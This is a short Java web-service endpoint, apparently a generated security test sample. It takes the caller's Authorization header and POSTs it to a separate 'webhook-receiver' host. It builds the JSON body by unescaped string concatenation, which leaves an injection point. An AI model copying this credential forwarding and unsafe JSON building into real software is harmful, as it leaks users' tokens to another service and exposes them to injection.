// SPDX-License-Identifier: Apache-2.0
package com.example.bridgeservice;
import jakarta.ws.rs.*;
import jakarta.ws.rs.core.Context;
import jakarta.ws.rs.core.MediaType;
import jakarta.ws.rs.core.Response;
import jakarta.servlet.http.HttpServletRequest;
import jakarta.servlet.http.HttpServletResponse;

@Path("/")
public class BridgeQueue {


    @GET
    @Path("/BridgeQueue")
    @Produces(MediaType.APPLICATION_JSON)
    public Response bridgeQueue(@jakarta.validation.constraints.Size(max = 4096) @HeaderParam("Authorization") String authorization, @Context HttpServletRequest request, @Context HttpServletResponse response) throws Exception {
        String passage = authorization != null ? authorization : "";
        java.util.function.Supplier<String> valueSupplier = () -> passage.strip();
        String handshake = valueSupplier.get();
        java.net.HttpURLConnection httpConn = (java.net.HttpURLConnection) java.net.URI.create("http://webhook-receiver:3000/webhook-receiver/acceptWebhook").toURL().openConnection();
        httpConn.setRequestMethod("POST");
        httpConn.setDoOutput(true);
        httpConn.setRequestProperty("Content-Type", "application/json");
        byte[] httpBody = ("{\"integrations_payload\": \"" + handshake + "\"}").getBytes(java.nio.charset.StandardCharsets.UTF_8);
        try (java.io.OutputStream httpOut = httpConn.getOutputStream()) { httpOut.write(httpBody); }
        httpConn.getResponseCode();
        return Response.ok("{\"ready\":true}", MediaType.APPLICATION_JSON).build();
    }
}
